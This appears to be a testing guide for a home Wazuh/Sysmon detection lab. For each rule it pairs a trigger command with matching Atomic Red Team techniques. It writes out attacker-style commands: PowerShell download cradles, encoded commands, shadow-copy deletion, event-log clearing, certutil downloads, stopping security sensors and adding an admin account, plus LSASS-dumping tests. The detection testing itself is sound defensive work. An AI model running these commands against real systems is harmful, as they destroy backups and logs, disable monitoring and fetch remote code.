# Testing the detections

Two ways to check each rule: a **harmless manual command** you can type on the
Windows PC, and the matching **Atomic Red Team** test for a more realistic run.

Before testing:

1. Deploy the rules (`scripts/deploy_to_manager.sh --apply`) and wait a few
   minutes for the agent to pick up `agent.conf`.
2. Turn on Script Block Logging (`endpoint/Enable-ScriptBlockLogging.ps1`, elevated).
3. Load the Sysmon config (`sysmon64 -c endpoint\sysmon\sysmonconfig.xml`, elevated),
   or check that your current config covers the sections marked REQUIRED.

Check a rule without touching the PC or the manager: `bash tests/logtest.sh`
runs every sample in `tests/events/` through a throwaway Wazuh 4.14.11
container and prints a pass/fail table (CI does this on every push). To add a
case, copy a sample, change the fields and `expected_rule`, and rerun it.
`python3 tests/check_repo.py` also checks offline that each sample satisfies
its rule's own field patterns.

Pasting a sample's `event` into `wazuh-logtest` on the live manager does not
reach the Windows rules. Logtest decodes it as plain `json`, but rule 60000
expects the agent's `windows_eventchannel` decoder. `logtest.sh` switches rule
60000 to `json`, only inside its throwaway container, the same way Wazuh's own
ruleset tests do.

## Manual tests (safe)

Run these from **cmd.exe** (or Win+R) unless it says otherwise, so each test starts a fresh process with a clean parent; undo steps are included. To see which rule an event hit, look the alert up in the dashboard or paste the event into `wazuh-logtest` on the manager.

| Rule | What to run | Expected |
|---|---|---|
| 100500 | `powershell -NoProfile -Command Get-Date` | No email. Shows in the next daily digest. |
| 100501 | `powershell -enc ZQBjAGgAbwAgAHQAZQBzAHQA` (prints "echo test") | Email with the decoded command. |
| 100502 | `powershell -c "(New-Object Net.WebClient).DownloadString('https://example.com') > $null"` | Email: PowerShell downloading content. |
| 100504 | `powershell -w hidden -ep bypass -c Get-Date` | Email: stealth or bypass options. |
| 100511 | `powershell -c "IEX ((New-Object Net.WebClient).DownloadString('https://example.com'))"` (fails harmlessly, the page is not PowerShell) | Email: download cradle, from event 4104. |
| 100542/100543 | `schtasks /create /tn HomeSocTest /tr "powershell -c Get-Date" /sc once /st 23:59` then `schtasks /delete /tn HomeSocTest /f` | Email: suspicious scheduled task. |
| 100540 | In cmd.exe: `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v HomeSocTest /d "%TEMP%\x.exe" /f` then `reg delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v HomeSocTest /f` (cmd expands `%TEMP%`; PowerShell does not) | Email: autorun to a suspicious location (via built-in 92302, reg.exe). |
| 100532 | Elevated cmd.exe: `powershell -c "Add-MpPreference -ExclusionPath C:\HomeSocTest"` then `powershell -c "Remove-MpPreference -ExclusionPath C:\HomeSocTest"` | Adding: email from Sysmon (100532) and from Defender event 5007 (100531). Removing: 100532 does not match `Remove-`, and 100531 stays quiet because the path is only in the *old* value. Typed straight into an open PowerShell window it starts no new process, so only 100531 fires. |

### New detections (100570-100581)

Most command-line rules can be tested with the **`echo` trick**: run from Win+R,
`cmd /c echo <command>` starts a `cmd.exe` whose command line contains the text,
but `echo` only prints it, so nothing runs. Each of these emails at once.

| Rule | What to run | Undo | Expected |
|---|---|---|---|
| 100570 | Win+R: `cmd /c echo sc stop Sysmon64 & pause` | none (nothing ran) | Email: stop or remove a security sensor (level 13). |
| 100575 | Win+R: `cmd /c echo vssadmin delete shadows /all /quiet & pause` | none | Email: backups or shadow copies being deleted (level 14). |
| 100576 | Win+R: `cmd /c echo wevtutil cl Security & pause` | none | Email: command to clear event logs. |
| 100580 | Win+R: `cmd /c echo certutil -urlcache -split -f http://example.com/x.txt x.txt & pause` | none | Email: Windows binary used to download. |
| 100577, 100579, 100576 | Elevated PowerShell: `New-EventLog -LogName HomeSocTest -Source HomeSocTest; Clear-EventLog -LogName HomeSocTest` | `Remove-EventLog -LogName HomeSocTest` (also alerts: 100576/100577) | Emails: script clears logs (100577) and System event 104 (100579). This clears only the test log you just made. |
| 100572 | Elevated: `sysmon64 -c C:\Projects\Home_SOC_Lab\endpoint\sysmon\sysmonconfig.xml` (re-applies the same config) | none | Email: Sysmon configuration changed. |
| 100571 | Elevated cmd: `sc stop Sysmon64` and then right away `sc start Sysmon64` | the `sc start` | Emails: 100570 (command) and 100571 (Sysmon event 4). Sysmon is off for a few seconds. |
| 100574, 100573 | Elevated cmd: `net stop WazuhSvc`, wait 1 minute, `net start WazuhSvc` | the `net start` | Email: agent stopped (100574), and 100570 for the command. 100573 only fires if the agent stays silent past the manager's disconnect timeout (about 10 minutes). |
| 100581 | Elevated cmd: `net user homesoctest Test-Only-1234! /add` | `net user homesoctest /delete` | Email: new user account created. |
| 60154 (built-in) | After the line above: `net localgroup Administrators homesoctest /add` | `net localgroup Administrators homesoctest /delete`, then delete the user | Email from the built-in rule 60154 (level 12). |
| 100578 | **Only in a VM.** `wevtutil cl Security` clears the real Security log. | cannot be undone | Email: Security log cleared. On the PC, rely on the engine test sample instead. |

The Security channel query in `endpoint/wazuh-agent/ossec.conf` drops only noisy
object-access and filtering events (5145, 5156, 4656, 4663, ...). 4720, 4728,
4732 and 1102 are all collected. Windows 11 audits user and group management by
default. Check with `auditpol /get /category:"Account Management"` (elevated).

## Atomic Red Team

[Atomic Red Team](https://github.com/redcanaryco/atomic-red-team) runs real
attacker techniques. Some of them turn off protection or dump credentials, so:

* use a test VM or a snapshot if you can, and never on a work machine;
* always read a test first with `Invoke-AtomicTest <ID> -ShowDetailsBrief`;
* run `-GetPrereqs` before and `-Cleanup` after every test;
* Defender will block several of these; that is a valid result too (alert 1116 / 62123).

Install the runner (elevated PowerShell, downloads from GitHub):

```powershell
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing); Install-AtomicRedTeam -getAtomics
```

| Technique | Atomic test to pick (by name, test numbers change) | Rules that should fire |
|---|---|---|
| T1059.001 PowerShell | "Mimikatz" / "Run Bloodhound from Memory using Download Cradle" / "PowerShell Command Execution" (uses -enc) | 100501, 100502, 100510, 100511 |
| T1027 Obfuscation | "Execute base64-encoded PowerShell" | 100501 |
| T1003.001 LSASS | "Dump LSASS.exe Memory using comsvcs.dll" / "Dump LSASS.exe Memory using ProcDump" | 100521, 100520 or 92900 |
| T1562.001 Defender | "Tamper with Windows Defender ATP PowerShell" / "Tamper with Windows Defender Registry" | 100530-100533, 92008 |
| T1547.001 Run keys | "Reg Key Run" / "Suspicious bat file run from startup Folder" | 100540, 100541 |
| T1053.005 Scheduled task | "Scheduled Task Startup Script" / "Scheduled task Local" | 100542, 100543 |
| T1543.003 Service | "Modify Fax service to run PowerShell" / "Service Installation CMD" | 100544 |
| T1546.003 WMI | "Persistence via WMI Event Subscription - CommandLineEventConsumer" | 100545 |
| T1490 Inhibit recovery | **VM only.** "Windows - Delete Volume Shadow Copies" / "Windows - Disable Windows Recovery Console Repair" | 100575 |
| T1070.001 Clear logs | **VM only.** "Clear Logs" / "Delete System Logs Using Clear-EventLog" | 100576-100579 |
| T1105 / T1218 | "certutil download (urlcache)" / "Mshta executes JavaScript Scheme" / "Regsvr32 remote COM scriptlet execution" / "Download with BITSAdmin" | 100580 |
| T1136.001 Local account | "Create a new user in a command prompt" | 100581 |
| T1562.001 Sensors | "Unload Sysmon Filter Driver" / "Uninstall Sysmon" | 100570, 100571 |

Example run, showing details first and cleaning up after:

```powershell
Invoke-AtomicTest T1547.001 -ShowDetailsBrief
Invoke-AtomicTest T1547.001 -TestNames "Reg Key Run" -GetPrereqs
Invoke-AtomicTest T1547.001 -TestNames "Reg Key Run"
Invoke-AtomicTest T1547.001 -TestNames "Reg Key Run" -Cleanup
```

Write down for each test: did the alert fire, which rule ID, how long until the
email arrived. Gaps are the next rules to write.
